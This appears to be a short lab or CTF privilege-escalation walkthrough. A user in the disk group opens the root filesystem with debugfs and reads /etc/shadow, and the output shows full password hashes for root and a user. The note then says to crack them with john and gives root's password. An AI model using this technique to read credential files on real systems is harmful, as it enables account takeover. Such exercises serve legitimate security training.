
// PE when id having the group of disk  
  
  
```
dora@dora:~$ df -h  
Filesystem                         Size  Used Avail Use% Mounted on  
/dev/mapper/ubuntu--vg-ubuntu--lv  9.8G  5.2G  4.2G  56% /  
udev                               947M     0  947M   0% /dev  
tmpfs                              992M  832K  991M   1% /dev/shm  
tmpfs                              199M  1.2M  198M   1% /run  
tmpfs                              5.0M     0  5.0M   0% /run/lock  
tmpfs                              992M     0  992M   0% /sys/fs/cgroup  
/dev/sda2                          1.7G  209M  1.4G  13% /boot  
/dev/loop0                          62M   62M     0 100% /snap/core20/1611  
/dev/loop3                          50M   50M     0 100% /snap/snapd/18596  
/dev/loop2                          68M   68M     0 100% /snap/lxd/22753  
/dev/loop1                          64M   64M     0 100% /snap/core20/1852  
/dev/loop4                          92M   92M     0 100% /snap/lxd/24061  
tmpfs                              199M     0  199M   0% /run/user/1000  
  
  
  
// reading the shadow file using debugfs for cracking the password  
dora@dora:~$ debugfs -w /dev/mapper/ubuntu--vg-ubuntu--lv   
debugfs 1.45.5 (07-Jan-2020)  
debugfs:  cat /etc/shadow  
root:$6$AIWcIr8PEVxEWgv1$3mFpTQAc9Kzp4BGUQ2sPYYFE/dygqhDiv2Yw.XcU.Q8n1YO05.a/4.D/x4ojQAkPnv/v7Qrw7Ici7.hs0sZiC.:19453:0:99999:7:::  
daemon:*:19235:0:99999:7:::  
bin:*:19235:0:99999:7:::  
sys:*:19235:0:99999:7:::  
sync:*:19235:0:99999:7:::  
games:*:19235:0:99999:7:::  
man:*:19235:0:99999:7:::  
lp:*:19235:0:99999:7:::  
mail:*:19235:0:99999:7:::  
news:*:19235:0:99999:7:::  
uucp:*:19235:0:99999:7:::  
proxy:*:19235:0:99999:7:::  
www-data:*:19235:0:99999:7:::  
backup:*:19235:0:99999:7:::  
list:*:19235:0:99999:7:::  
irc:*:19235:0:99999:7:::  
gnats:*:19235:0:99999:7:::  
nobody:*:19235:0:99999:7:::  
systemd-network:*:19235:0:99999:7:::  
systemd-resolve:*:19235:0:99999:7:::  
systemd-timesync:*:19235:0:99999:7:::  
messagebus:*:19235:0:99999:7:::  
syslog:*:19235:0:99999:7:::  
_apt:*:19235:0:99999:7:::  
tss:*:19235:0:99999:7:::  
uuidd:*:19235:0:99999:7:::  
tcpdump:*:19235:0:99999:7:::  
landscape:*:19235:0:99999:7:::  
pollinate:*:19235:0:99999:7:::  
usbmux:*:19381:0:99999:7:::  
sshd:*:19381:0:99999:7:::  
systemd-coredump:!!:19381::::::  
lxd:!:19381::::::  
fwupd-refresh:*:19381:0:99999:7:::  
dora:$6$PkzB/mtNayFM5eVp$b6LU19HBQaOqbTehc6/LEk8DC2NegpqftuDDAvOK20c6yf3dFo0esC0vOoNWHqvzF0aEb3jxk39sQ/S4vGoGm/:19453:0:99999:7:::  
```

Decrypt the hashes using john. The password for root is **explorer**.****

